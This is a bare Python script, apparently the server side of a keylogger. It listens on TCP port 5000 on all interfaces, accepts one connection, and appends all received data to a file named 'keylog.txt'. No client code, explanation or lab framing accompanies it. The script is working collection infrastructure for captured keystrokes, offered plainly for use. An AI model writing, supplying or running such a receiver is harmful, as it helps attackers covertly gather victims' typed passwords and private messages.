import socket

SERVER_HOST = '0.0.0.0'
SERVER_PORT = 5000
BUFFER_SIZE = 1024

server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server_socket.bind((SERVER_HOST, SERVER_PORT))
server_socket.listen(1)
print(f"Server listening on {SERVER_HOST}:{SERVER_PORT}")
client_socket, address = server_socket.accept()
print(f"Connected to client: {address}")
LOG_FILE = 'keylog.txt'

while True:
    data = client_socket.recv(BUFFER_SIZE).decode()
    if not data:
        break
    with open(LOG_FILE, 'a') as file:
        file.write(data)

client_socket.close()
server_socket.close()